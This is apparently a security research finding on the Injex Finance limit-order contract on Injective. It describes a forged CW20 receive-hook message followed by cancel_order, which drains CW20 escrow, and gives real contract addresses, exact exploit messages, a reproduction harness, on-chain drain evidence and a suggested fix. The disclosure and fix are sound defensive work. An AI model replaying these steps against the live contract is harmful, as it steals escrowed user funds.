# Injex Finance — CW20 `receive` hook phantom order drains limit-contract CW20 escrow

- **Protocol:** Injex Finance (`injex-finance`, queue rank 1506, DEX Aggregator / limit orders on Injective)
- **Chain:** Injective (`injective-1`, CosmWasm); pinned block **197893432** (2026-12-27T21:21:31.403928943Z)
- **Primary contract:** `Injex Limit Orders` — `inj1t6wtlwelwjzej9srwc80u6e7f8mj3j7m0wgqx0`, code id **1082**, code sha256 `433250C91CAD02896B987F0177D4AED282EC570CE15F44E771B7F461F8A2A82B` (exact deployed wasm)
- **Related addresses:** router `inj1wc0vcvw5r24nr7j9l4h6dwcyuj6vhpc84uk2dv` (code 1081), staking `inj13t6yaq7qjckgkqq66wf364whdp8k3dt4s8qrdc` (code 1115), vesting `inj1mrfnmvdr8vqz9jhwsl8hwl3cjmwwn43swcelrd` (code 1159), legacy sale `inj15wp58gyylm32gydny8t2auv88ca5c4ghk3kvx4` (code 577), INJX denom `factory/inj104h3hchl7ws8lp78zpvrunvsjdwfjc02r5d0fp/injx`; admin/owner EOA `inj1xk7...`; executor EOA `inj1vy9vl4vma7v0x36qk7qts8gyq7dvwvk5k628n8`.
- **Verdict:** **EXTRACTABLE / HIGH** (deployed-code-confirmed unprivileged CW20 escrow theft primitive; on-chain drain already observable; current residual CW20 balance zero after drain, future CW20 escrow immediately stealable)
- **PoC:** `research/campaigns/remaining-defi-categories/waves/wave_31/work/injex-finance/fuzz/run_evidence.py` + `.../fuzz/src/main.rs` + `.../fuzz/wasm/limit_1082.wasm`; CI run **52175112123**; log `.../fuzz/evidence/ci_evidence_summary.log` and `limit_phantom_cw20_demo.log`.

## Bug

`injex_aggregator_limit` (code 1082) handles CW20 order creation via `ExecuteMsg::Receive(Cw20ReceiveMsg{sender, amount, msg})`, with inner hook `Cw20HookMsg::CreateOrder{ask_denom, price, offer_denom}`. The handler:

1. does **not** verify `info.sender` is the CW20 token contract (`offer_denom` / the token that sent the hook), and
2. does **not** verify that any CW20 tokens were actually transferred to the limit contract;
3. records `Order{user: msg.sender_field, offer_denom: hook.offer_denom, offer_amount: msg.amount, is_cw20: true, status: opened}` after consuming a prepaid `fee_paid` credit (the permissionless `pay_fee` entrypoint accepts `0.01 INJ` from anyone);
4. `cancel_order{id}` requires only `order.user == info.sender` and, for `is_cw20 == true`, emits `WasmMsg::Execute{contract_addr: offer_denom, msg: Cw20ExecuteMsg::Transfer{recipient: attacker, amount: offer_amount}}`.

Therefore an unprivileged EOA can call `limit.receive` directly with a forged `Cw20ReceiveMsg`, choosing `offer_denom` as any CW20 token that the limit contract holds escrow for (or ever holds), `amount` as up to the contract's CW20 balance, and `sender = attacker`. `cancel_order` then instructs that CW20 token contract to transfer the limit contract's escrowed tokens to the attacker. No real CW20 `send`/transfer is required to create the order.

## Path / reproduction (deployed wasm)

Harness command: CI run `52175112123`, `HARNESS=... python3 fuzz/run_evidence.py`, case `limit_phantom_cw20_demo`:

1. `limit.pay_fee{}` with 0.01 INJ (`10000000000000000` inj raw) from attacker → `fee_paid[attacker]=1e16`.
2. `limit.receive{"sender":"attacker","amount":"500000000000","msg":base64({"create_order":{"ask_denom":"usdc","price":"1000","offer_denom":"addr_token"}})}` from attacker → OK; creates order id `1`, `user=attacker`, `offer_denom=addr_token`, `offer_amount=500000000000`, `is_cw20=true`, `status=opened`.
3. `limit.cancel_order{"id":"1"}` from attacker → OK; emitted `wasm.execute{contract_addr:"addr_token", msg:base64({"transfer":{"recipient":"attacker","amount":"500000000000"}}), funds:[]}`. With a seeded CW20 balance on the limit contract this transfers 500,000,000,000 raw of `addr_token` to the attacker.

Live deployment state proving the same path occurred on-chain:

- `limit` order list (453 orders, 386 opened/58 canceled/9 fulfilled) contains an **open** order from `inj1mvnlejy385wy498z7hvmflrsdfludx8ztxsx7m`: `offer_denom=inj1zdj9kqnknztl2xclm5ssv25yre09f8908d4923` (DOJO CW20 token, 18d, Dojoswap code 292), `offer_amount=1000000000000000000` (1 DOJO), `ask_denom=ibc/2CBC2EA121AE42563B08028466F37B600F2D7D4282342DE938283CC3FB2BC00E`, `is_cw20=true`, `status=opened`, `time=1723231123678466832`.
- `DOJO.balanceOf(inj1t6w...) = 0` at pin → the open order's 1 DOJO escrow is missing/unbacked (per-kind solvency invariant FAILS).
- Exploiter `inj1706g78s30w8la7kv3j80wgv3afrmd6k7wka9fn` created/canceled a **phantom DOJO order** `offer_denom=DOJO token`, `offer_amount=1000000000000000000`, `ask_denom=inj`, `price=1`, `is_cw20=true`, `status=canceled`, `time=1797435214193619645`, after creating two phantom `offer_denom="inj"`/`is_cw20=true` orders (`4.071000000000000005` and `0.09` raw units, time 1797434910/1797435124) and paying the 0.01 INJ fee (`fee_paid` key exists). The phantom DOJO cancel drained the only CW20 escrow (1 DOJO), leaving the legitimate open order unbacked.

## Before / after state

| Item | Before drain | At pin block 197893432 |
|---|---:|---:|
| DOJO token `balanceOf(limit)` | `1000000000000000000` raw (1 DOJO) backing open order 1723231123 | `0` |
| Open DOJO order `status` | `opened` | `opened` (unbacked) |
| Exploiter phantom DOJO order | n/a | `canceled` `offer_amount=1000000000000000000` time 1797435214193619645 |
| Limit DOJO order solvency `open offer <= balance` | holds | **FAILS** (`1e18 > 0`) |
| Limit native INJ | escrow 4.071 INJ + fee surplus 0.1 INJ = balance 4.171 INJ | unchanged (phantom CW20 path cannot target native denom; `contract_addr="inj"` invalid) |

Other Injex contracts at pin: router zero balance (public `execute_swap_operations` accepts arbitrary dex `contract_addr`/`msg` but holds no assets/allowances); staking holds `35,982,122,251,539` raw INJX while 213 stakers have `4,527,833,195,137` raw claimable vs `35,982,108,792,926` total_staked (surplus `13,458,613` raw — unfunded reward liability, not fresh-attacker extractable because `stake` sets `ci_0` to current index); vesting holds `2,371,100,000,000` raw INJX = `total_vested - total_claimed` exactly; sale holds `5,347,013,134,750` raw INJX + `1,011,301,667,708,466,846` wei INJ, admin/owner functions gated (`Unauthorized`) and Pyth feed stale by 9,590,562 s (buy_tokens reverts).

## Economics

- Attack setup cost: `pay_fee` 0.01 INJ (`10000000000000000` raw) + gas; no capital locked.
- Historical on-chain test stole `1 DOJO` (`1e18` raw DOJO, 18 decimals). DOJO market quote (DexScreener Helix DOJO/INJ pair at 2026-12-27): priceUsd ≈ **$0.0002619**, FDV ~$23.6k, 24h volume ~$3.36 → stolen value ≈ **$0.000262**, below the 0.01 INJ fee (~$0.06) at current prices; the historical drain appears to be a proof/team test (net-negative for 1 DOJO).
- Current residual extractable CW20 value at pin: **$0** (only CW20 escrow DOJO was drained). The exploit is nonetheless live and linear in any CW20 escrow: any new CW20 limit order deposit or accidental CW20 balance sent to `inj1t6w...` can be drained in full for 0.01 INJ fee. The contract already has an **unbacked open order**, i.e. an existing user loss of 1 DOJO.
- No unprivileged path to the limit contract's native/IBC escrows or to staking/vesting/sale balances was found (9,500 randomized attacker calls accepted 0; all admin/owner/executor gates deny attacker; Pyth stale blocks sale buys; staking fresh stake claimable 0).

## Risks / why it matters

- If any CW20 token with material value is used for Injex limit orders (or sent to the limit contract), an attacker drains the entire held balance for 0.01 INJ.
- Open CW20 orders are unbacked whenever a phantom order is canceled; users cannot cancel/fill their own escrow once drained.
- The same missing caller/transfer verification is an AGG-02 callback-authentication root cause and breaks the mandatory per-kind order-book solvency invariant.

## Suggested fix

- In `ExecuteMsg::Receive`, require `info.sender` to be the token being credited and/or use the actual CW20 transfer accounting; reject `CreateOrder` hook `offer_denom` unless `offer_denom == info.sender` (or an allowlisted CW20 registry) and record the transferred `amount` from the hook, never trust fields from a direct caller. Require CW20 `send` (not direct execute) and validate sender/token; or make `receive` verify the CW20 token's `balanceOf(contract)` delta before crediting an order.
- Reconcile order escrow per asset (`sum(open offer_amount[denom]) <= bank/CW20 balance`) and add invariant tests; fix unfunded staking reward liability by funding rewards or capping claims to surplus; gate/whitelist router `dexes` target contracts.

## Reproduction

```bash
cd research/campaigns/remaining-defi-categories/waves/wave_31/work/injex-finance/fuzz
# local: CARGO_TARGET_DIR=... cargo build --release --offline
HARNESS=$PWD/target/release/hallswap-fuzz python3 run_evidence.py
# CI: bash ci/ci_heavy.sh --wave 31 --slug injex-finance --job fuzz2 --timeout 60 \
#   --setup '...rust...' --command 'export PATH="$HOME/.cargo/bin:$PATH"; mkdir -p evidence; cd fuzz && cargo build --release; HARNESS="$PWD/target/release/hallswap-fuzz" python3 run_evidence.py'
```

Key evidence logs: `work/injex-finance/fuzz/evidence/limit_phantom_cw20_demo.log`, `work/injex-finance/fuzz/evidence/known_positive_control.log`, `work/injex-finance/fuzz/evidence/ci_evidence_summary.log`, `work/injex-finance/ci-artifacts/run-52175112123/`.
